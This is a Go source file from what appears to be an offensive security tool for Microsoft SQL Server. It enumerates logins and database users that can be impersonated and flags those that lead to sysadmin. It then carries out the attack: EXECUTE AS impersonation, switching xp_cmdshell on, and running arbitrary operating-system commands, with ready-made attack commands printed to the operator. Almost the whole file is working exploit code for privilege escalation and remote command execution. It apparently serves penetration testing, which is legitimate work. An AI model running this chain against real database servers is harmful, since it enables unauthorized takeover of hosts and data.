package mssql

import (
	"fmt"
	"strings"

	"github.com/stingrai-io/stingad/internal/output"
)

// EnumerateImpersonation finds all impersonatable logins and users
func EnumerateImpersonation(hostname string) ([]*ImpersonationTarget, error) {
	output.PrintHeader("MSSQL Impersonation Enumeration")
	output.PrintInfo("Target: %s", hostname)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	currentLogin, _, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Connected as: %s", currentLogin)
	output.Print("")

	// Check if already sysadmin
	isSysadmin, _ := checkSysadmin(conn)
	if isSysadmin {
		output.PrintWarning("You already have SYSADMIN privileges!")
		output.PrintInfo("No need for impersonation - you have full control")
		output.Print("")
	}

	output.PrintInfo("Enumerating impersonatable logins...")

	// Get impersonatable logins
	logins, err := getImpersonatableLogins(conn)
	if err != nil {
		output.PrintWarning("Failed to enumerate logins: %v", err)
		logins = []*ImpersonationTarget{}
	}

	output.PrintInfo("Enumerating impersonatable users in databases...")

	// Get impersonatable users in master database
	users, err := getImpersonatableUsers(conn, "master")
	if err != nil {
		output.PrintVerbose("Failed to enumerate users in master: %v", err)
		users = []*ImpersonationTarget{}
	}

	// Combine results
	allTargets := append(logins, users...)

	if len(allTargets) == 0 {
		output.PrintWarning("No impersonatable logins or users found")
		output.PrintInfo("You may not have IMPERSONATE permissions on this server")
		return nil, nil
	}

	output.Print("")
	output.PrintSuccess("Found %d impersonation target(s):", len(allTargets))
	output.Print("")

	sysadminTargets := 0

	for _, target := range allTargets {
		icon := "[+]"
		if target.IsSysadmin {
			icon = "[!]"
			sysadminTargets++
		}

		output.PrintInfo("%s %s (%s)", icon, target.Name, target.Type)

		if target.IsSysadmin {
			output.PrintError("    SYSADMIN: YES (privilege escalation path!)")
		} else {
			output.PrintInfo("    SYSADMIN: NO")
		}

		if len(target.ServerRoles) > 0 {
			output.PrintVerbose("    Server Roles: %s", strings.Join(target.ServerRoles, ", "))
		}

		if target.CanEnableXPCmd {
			output.PrintWarning("    Can Enable xp_cmdshell: YES")
		}

		// Show attack command
		if target.Type == "LOGIN" {
			output.PrintInfo("    Command: stingad mssql-impersonate --target %s --as %s --command \"whoami\"", hostname, target.Name)
		} else if target.Type == "USER" {
			output.PrintInfo("    Command: EXECUTE AS USER = '%s'; EXEC xp_cmdshell 'whoami'", target.Name)
		}

		output.Print("")
	}

	if sysadminTargets > 0 {
		output.Print("═══════════════════════════════════════════════════════════")
		output.PrintError("CRITICAL: %d impersonation target(s) have SYSADMIN!", sysadminTargets)
		output.PrintWarning("This is a direct privilege escalation path!")
		output.Print("")
	}

	return allTargets, nil
}

// ImpersonateAndExecute impersonates a login/user and executes command
func ImpersonateAndExecute(hostname, target, targetType, command string) (*CommandResult, error) {
	output.PrintHeader("MSSQL Impersonation Attack")
	output.PrintInfo("Target Server: %s", hostname)
	output.PrintInfo("Impersonate: %s (%s)", target, targetType)
	output.PrintInfo("Command: %s", command)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	currentLogin, _, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Connected as: %s", currentLogin)

	// Step 1: Impersonate
	output.Print("")
	output.PrintInfo("Step 1: Impersonating as %s...", target)

	if strings.ToUpper(targetType) == "LOGIN" || targetType == "" {
		if err := executeAsLogin(conn, target); err != nil {
			isPermError, _, msg := parseSQLError(err)
			if isPermError {
				return nil, fmt.Errorf("impersonation failed (permission denied): %s", msg)
			}
			return nil, fmt.Errorf("impersonation failed: %w", err)
		}
	} else if strings.ToUpper(targetType) == "USER" {
		if err := executeAsUser(conn, target, "master"); err != nil {
			return nil, fmt.Errorf("user impersonation failed: %w", err)
		}
	} else {
		return nil, fmt.Errorf("invalid target type: %s (must be LOGIN or USER)", targetType)
	}

	// Verify impersonation
	newLogin, newUser, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Impersonation successful!")
	output.PrintInfo("    Original: %s", currentLogin)
	output.PrintInfo("    Current: %s (user: %s)", newLogin, newUser)

	// Check if now sysadmin
	isSysadmin, _ := checkSysadmin(conn)
	if isSysadmin {
		output.PrintError("    SYSADMIN: YES (privilege escalation successful!)")
	}

	// Step 2: Check/Enable xp_cmdshell
	output.Print("")
	output.PrintInfo("Step 2: Checking xp_cmdshell status...")
	enabled, err := CheckXPCmdshellStatus(conn)
	if err != nil {
		revertImpersonation(conn)
		return nil, fmt.Errorf("failed to check xp_cmdshell: %w", err)
	}

	if !enabled {
		output.PrintWarning("xp_cmdshell is disabled, attempting to enable...")
		if err := EnableXPCmdshell(conn); err != nil {
			revertImpersonation(conn)
			return nil, fmt.Errorf("failed to enable xp_cmdshell: %w", err)
		}
		output.PrintSuccess("xp_cmdshell enabled")
	} else {
		output.PrintSuccess("xp_cmdshell is enabled")
	}

	// Step 3: Execute command
	output.Print("")
	output.PrintInfo("Step 3: Executing command...")

	outputLines, err := executeXPCmdshell(conn, command)
	if err != nil {
		revertImpersonation(conn)
		return nil, fmt.Errorf("execution failed: %w", err)
	}

	output.Print("")
	output.PrintHeader("Command Output")
	for _, line := range outputLines {
		if line != "" {
			output.Print("%s", line)
		}
	}

	// Revert impersonation
	revertImpersonation(conn)

	output.Print("")
	output.PrintSuccess("Command executed successfully")

	return &CommandResult{
		Output:     outputLines,
		Success:    true,
		ExecutedAs: target,
	}, nil
}

// CheckImpersonationPath checks if impersonation chain leads to sysadmin
func CheckImpersonationPath(hostname string) error {
	output.PrintHeader("MSSQL Impersonation Path Analysis")
	output.PrintInfo("Target: %s", hostname)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	// Check current privileges
	isSysadmin, _ := checkSysadmin(conn)
	if isSysadmin {
		output.PrintWarning("You already have SYSADMIN - no escalation needed!")
		return nil
	}

	// Get impersonatable logins
	logins, err := getImpersonatableLogins(conn)
	if err != nil {
		return fmt.Errorf("failed to enumerate logins: %w", err)
	}

	// Check for direct path to sysadmin
	for _, login := range logins {
		if login.IsSysadmin {
			output.PrintError("DIRECT PATH FOUND: %s (LOGIN) → SYSADMIN", login.Name)
			output.PrintInfo("Command: stingad mssql-impersonate --target %s --as %s --command \"whoami\"", hostname, login.Name)
			output.Print("")
		}
	}

	return nil
}

// getImpersonatableLogins finds logins that can be impersonated
func getImpersonatableLogins(conn *Connection) ([]*ImpersonationTarget, error) {
	query := `
		SELECT DISTINCT
			pr.name,
			pr.type_desc
		FROM sys.server_permissions AS pe
		INNER JOIN sys.server_principals AS pr ON pe.grantor_principal_id = pr.principal_id
		WHERE pe.permission_name = 'IMPERSONATE'
	`

	rows, err := conn.Query(query)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var targets []*ImpersonationTarget
	for rows.Next() {
		var name, typeDesc string
		if err := rows.Scan(&name, &typeDesc); err != nil {
			continue
		}

		target := &ImpersonationTarget{
			Name: name,
			Type: "LOGIN",
		}

		// Check if this login is sysadmin
		isSysadmin, _ := checkLoginIsSysadmin(conn, name)
		target.IsSysadmin = isSysadmin

		if isSysadmin {
			target.CanEnableXPCmd = true
		}

		// Get server roles (if possible)
		// This would require impersonating first, so we skip for now

		targets = append(targets, target)
	}

	return targets, nil
}

// getImpersonatableUsers finds users in a database that can be impersonated
func getImpersonatableUsers(conn *Connection, database string) ([]*ImpersonationTarget, error) {
	query := fmt.Sprintf(`
		USE %s;
		SELECT DISTINCT
			dp.name
		FROM sys.database_permissions AS dbpe
		INNER JOIN sys.database_principals AS dp ON dbpe.grantee_principal_id = dp.principal_id
		WHERE dbpe.permission_name = 'IMPERSONATE' AND dbpe.class = 1
	`, database)

	rows, err := conn.Query(query)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var targets []*ImpersonationTarget
	for rows.Next() {
		var name string
		if err := rows.Scan(&name); err != nil {
			continue
		}

		target := &ImpersonationTarget{
			Name: name,
			Type: "USER",
		}

		// Check database roles
		roles, _ := getDatabaseRoles(conn, database)
		target.DatabaseRoles = roles

		// Check if db_owner (can often escalate)
		for _, role := range roles {
			if strings.EqualFold(role, "db_owner") {
				target.CanEnableXPCmd = true
				break
			}
		}

		targets = append(targets, target)
	}

	return targets, nil
}

// executeAsUser impersonates a database user
func executeAsUser(conn *Connection, userName, database string) error {
	// Check if database is trustworthy (required for cross-database impersonation)
	trustworthy, err := getTrustworthyDatabases(conn)
	if err != nil {
		output.PrintVerbose("Failed to check trustworthy databases: %v", err)
	} else {
		isTrustworthy := false
		for _, db := range trustworthy {
			if strings.EqualFold(db, database) {
				isTrustworthy = true
				break
			}
		}

		if !isTrustworthy {
			output.PrintWarning("Database '%s' is not trustworthy", database)
			output.PrintInfo("User impersonation may have limited privileges")
		}
	}

	// Sanitize user name
	sanitized := sanitizeCommand(userName)

	stmt := fmt.Sprintf("USE %s; EXECUTE AS USER = '%s'", database, sanitized)
	output.PrintVerbose("SQL: %s", stmt)

	_, err = conn.conn.Exec(stmt)
	return err
}
